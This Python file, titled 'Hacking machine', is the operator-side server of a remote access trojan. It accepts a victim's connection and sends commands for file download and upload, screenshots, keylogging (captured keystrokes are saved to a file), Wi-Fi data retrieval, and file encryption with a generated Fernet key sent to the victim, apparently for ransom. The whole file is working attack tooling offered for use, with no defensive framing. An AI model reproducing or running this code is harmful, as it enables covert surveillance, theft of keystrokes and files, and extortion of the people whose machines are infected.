# Hacking machine
import socket
import os
import time
import tqdm
from cryptography.fernet import Fernet
import sys
import pickle

SERVER_HOST = "192.168.0.109"
SERVER_PORT = 5003
# send 1024 (1kb) a time (as buffer size)
BUFFER_SIZE = 4096
# create a socket object
s = socket.socket()

# bind the socket to all IP addres
# ses of this host
s.bind((SERVER_HOST, SERVER_PORT))

s.listen(5)
print(f"Listening as {SERVER_HOST}:{SERVER_PORT} ...")

# accept any connections attempted
client_socket, client_address = s.accept()
print(f"{client_address[0]}:{client_address[1]} Connected!")

# just sending a message, for demonstration purposes
message = "Hello and Welcome".encode()
client_socket.send(message)

def pwd():
    pwd = client_socket.recv(BUFFER_SIZE).decode()
    print(pwd)

def cls():
    os.system("clear")

def download(file_name):
    time.sleep(1)
    client_socket.send(file_name.encode('utf-8'))
    time.sleep(1)
    print('start saving ...')
    with open(file_name, 'wb') as f:
        while True:
            data = client_socket.recv(4096) # Receive data in chunks
            print('recieved !')
            if b'<END>' in data:
                f.write(data)
                print('done')
                break
            print('start writing', data)
            f.write(data)
            print('wrote')
    print("File received successfully.")

def upload(file_name):
    time.sleep(1)
    with open(file_name, 'rb') as f:
        while True:
            data = f.read(4096) # Read in chunks
            if not data:
                client_socket.send(b'<END>')
                break
            client_socket.sendall(data)
    print("File sent successfully.")

def generate_key():
    masterKey = Fernet.generate_key()
    key = masterKey.decode()
    with open('encryption_key.key', 'wb') as k:
        k.write(masterKey)
    k.close()
    print(masterKey)
    print(key)
    return key

def KeyLogger():
    try:
        while True:
            key_logs = client_socket.recv(BUFFER_SIZE).decode()
            #key_logs = pickle.loads(key_logs)
            print("Key_lgos: ", key_logs)

            key_to_write = "".join(key_logs)
            print(key_to_write)
            
            with open("keyfile.txt", "w") as file:
                file.write(key_to_write)
            print(f"saved: {key_to_write}")
            total_characters = 0
            total_characters += len(key_logs)
            print(total_characters)

            if total_characters > int(command[10:]):
                break
    except KeyboardInterrupt:
        print("keylogger stoped")
        
def info():
    results = client_socket.recv(BUFFER_SIZE)
    print(results.decode())

while True:
    # get the command from prompt
    command = input("Enter the command you wanna execute:")
    # send the command to the client
    client_socket.send(command.encode(encoding='utf-8', errors='strict'))

    if command.lower() == "ls":
        print(client_socket.recv(BUFFER_SIZE).decode())

    elif command.lower().startswith("cd"):
        new_dir = command[3:]
        print(new_dir)

    elif command.lower() == "pwd":
        pwd()

    elif command.lower() == "clear":
        cls()

    elif command.lower().startswith("download"):
        file_name = command[9:]
        download(file_name)

    elif command.lower().startswith("upload"):
        file_name = command[7:]
        upload(file_name)

    elif command.lower() == "screen":
        download('screen.png')
    
    elif command.lower().startswith("encrypt"):
        key = generate_key()
        client_socket.send(key.encode())
        print("key sent: ", key)
    
    elif command.lower().startswith("decrypt"):
        key = input("Encryption Key: ")
        client_socket.send(key.encode())
        print("key sent: ", key)

    elif command.lower().startswith("keylogger"):
        KeyLogger()

    elif command.lower() == "wifi":
        data = client_socket.recv(BUFFER_SIZE).decode()
        print(data)
    
    elif command.lower() == "esc":
        pass

    elif command.lower() == "info":
        info()

    elif command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break

    else:
        # retrieve command results
        #results = client_socket.recv(BUFFER_SIZE).decode()
        # print them
        print("Commnand not found !")
# close connection to the client
client_socket.close()
# close server connection
s.close()